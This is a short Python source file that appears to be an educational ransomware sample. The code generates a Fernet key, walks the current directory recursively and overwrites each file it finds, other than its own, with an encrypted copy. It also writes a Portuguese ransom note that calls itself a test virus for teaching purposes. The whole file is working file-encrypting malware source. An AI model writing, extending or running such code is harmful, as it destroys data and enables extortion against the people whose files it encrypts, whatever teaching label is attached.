from cryptography.fernet import Fernet
import os

def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

def load_key():
    return open("secret.key", "rb").read()

def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        original = file.read()
    encrypted = fernet.encrypt(original)
    with open(file_path, "wb") as encrypted_file:
        encrypted_file.write(encrypted)

def find_files(directory):
    list = []
    for root, dirs, files in os.walk(directory):
        for file in files:
            if file != "secret.key" and file != "ransonware.py" and file != "ransom_note.txt" and file != "decriptography.py":
                list.append(os.path.join(root, file))
    return list

def generate_ransom_note():
    note = """Arquivos criptografados!, este é um virus de teste para fins didáticos,
    simulando uma situação real, de como um ataque de um ransomware pode afetar você ou sua empresa."""
    with open("ransom_note.txt", "w") as f:
        f.write(note)

def main():
    generate_key()
    key = load_key()
    files = find_files(".")
    generate_ransom_note()
    for file in files:
        encrypt_file(file, key)
